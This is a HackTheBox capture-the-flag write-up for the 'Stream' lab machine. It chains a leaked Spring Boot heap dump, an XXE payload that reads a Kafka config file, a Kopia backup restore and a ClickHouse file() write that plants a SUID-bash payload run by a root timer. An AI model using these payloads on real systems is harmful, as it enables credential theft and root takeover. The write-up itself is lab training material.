---
title: "HackTheBox — Stream"
machine: "Stream"
image: /machines/stream.png
platform: "HackTheBox"
difficulty: "Medium"
os: "Linux (Ubuntu 24.04)"
season: "Season 12"
points: 30
date: "2026-10-10"
tags: ["linux", "spring-boot", "xxe", "clickhouse", "kafka", "kopia", "systemd", "privilege-escalation"]
summary: "An airport AIDX stack: a Spring Boot heap dump leaks ClickHouse creds, an XXE in the XML ingest path reads more credentials, a Kopia backup repo coughs up the ClickHouse default password, and a root DLQ-draining service runs a Python file you can overwrite via ClickHouse's file() — root."
repo: "https://github.com/giuskywalkerxyz/htb-writeups-retired/tree/main/Stream"
---

## Overview

```
Spring Boot /actuator heapdump → ClickHouse creds (svc_events) →
XXE via AIDX XML (ingest → Kafka → ClickHouse) reads server.properties →
Kafka/SSH creds (svc_infra) → SSH + su martin_cole → user →
Kopia restore of logs → ClickHouse default password → INSERT INTO FUNCTION file() →
root systemd aidx-dlq-drainer executes it from the DLQ → root
```

An airport data-exchange (AIDX) stack. A leaked Spring Boot heap dump gives a ClickHouse
service account; an XXE in the XML ingest path reads Kafka's config for more credentials; a
Kopia backup repo coughs up the ClickHouse `default` password; and a root DLQ-draining service
runs a Python "formatter" you can overwrite via ClickHouse's `file()` function.

## 1. Recon

`22` SSH · `80` nginx 1.24 (routes to the `api` vhost) · `8081` Uvicorn (AIDX ingest).
Vhosts: `api` / `htb-airport` / `db` under `.htb-airport.htb`. Reach them with
`curl --resolve <vhost>:80:<target> ...`.

## 2. Foothold — Spring Boot heap dump

- `GET http://api.htb-airport.htb/actuator` exposes **`heapdump`**.
- `curl .../actuator/heapdump -o heapdump` (~49 MB) → `strings heapdump | grep -i SVC_EVENTS`.
- The HikariCP `DataSourceConfig` holds the plaintext user `svc_events` and its password.
  > Credentials are **per-instance** — pull them from your own dump, don't reuse a writeup's.

## 3. XXE — AIDX ingest → ClickHouse

- `POST /feeds/aidx` (8081) accepts XML; ingest only checks that the 4 required elements are
  present and that it "is XML", then forwards to the Kafka topic `aidx.flightleg.raw.v1`.
- A downstream parser (XXE-vulnerable) parses it into `partner_feed.flightleg_json` (field `airline`).

```xml
<!DOCTYPE x [<!ENTITY xxe SYSTEM "file:///opt/kafka_2.13-4.3.1/config/server.properties">]>
<!-- ... required elements ... <Airline>&xxe;</Airline> ... -->
```

- Read it back through the ClickHouse HTTP interface as `svc_events`:
  `SELECT airline FROM partner_feed.flightleg_json ORDER BY ingested DESC LIMIT 1 FORMAT TabSeparatedRaw`.
- `server.properties` yields
  `listener.name.sasl_plaintext.plain.sasl.jaas.config ... user_svc_infra="<password>"`.

## 4. Lateral movement — svc-infra → martin_cole

- `sshpass -p '<svc_infra_password>' ssh svc-infra@<target>` (Kafka password reused for SSH).
- `su martin_cole` (needs a pty) with a **static password** → **user flag**.
- Direct SSH as `martin_cole` works with the same password.

## 5. Privilege escalation — Kopia → ClickHouse default → file() → systemd (DLQ)

- `~/backups` is an already-connected **Kopia** repo. `kopia snapshot list --all` → a `ch-logs` snapshot.
- `kopia snapshot restore <snapshotID> /tmp/restore` → `clickhouse-server.err.log` contains an
  `ALTER USER default IDENTIFIED BY '<password>'` line (logged as a syntax error; the password is that token).
- The ClickHouse `default` user (127.0.0.1:8123) has the **FILE** grant.
- A root service `aidx-dlq-drainer.timer` (every 2 min) runs `dlq_drainer.py`, which for each DLQ
  message runs `python3 /var/lib/clickhouse/user_files/aidx_quarantine.py` **as root**.
- Overwrite that formatter via ClickHouse:
  ```sql
  SET engine_file_truncate_on_insert = 1;
  INSERT INTO FUNCTION file('/var/lib/clickhouse/user_files/aidx_quarantine.py','LineAsString')
  SELECT 'import os; os.system("cp /bin/bash /tmp/rb && chmod 6755 /tmp/rb")';
  ```
- **Trigger the DLQ**: send the ingest an XML that passes the light check (has the 4 elements and
  "is XML") but **fails the real parser** (malformed — e.g. an undefined entity, a mismatched tag,
  or an unclosed root). It lands in `aidx.flightleg.dlq.v1` as `malformed_xml`; on the next tick the
  root drainer runs the formatter → `/tmp/rb` SUID bash → `/tmp/rb -p` → **root flag** (~10 s).

## Lessons

- Spring Boot `/actuator/heapdump` is a credential goldmine — always check it.
- A permissive ingest ("is it XML?") in front of a real XXE-prone parser is exploitable even when ingest itself looks safe.
- Backup repos (Kopia/restic/borg) often restore secrets the live box has rotated away.
- `INSERT INTO FUNCTION file()` with the FILE grant writes arbitrary files; chain it with any root job that executes what you wrote.

## References

- securitywalay.com writeup (chain reference).
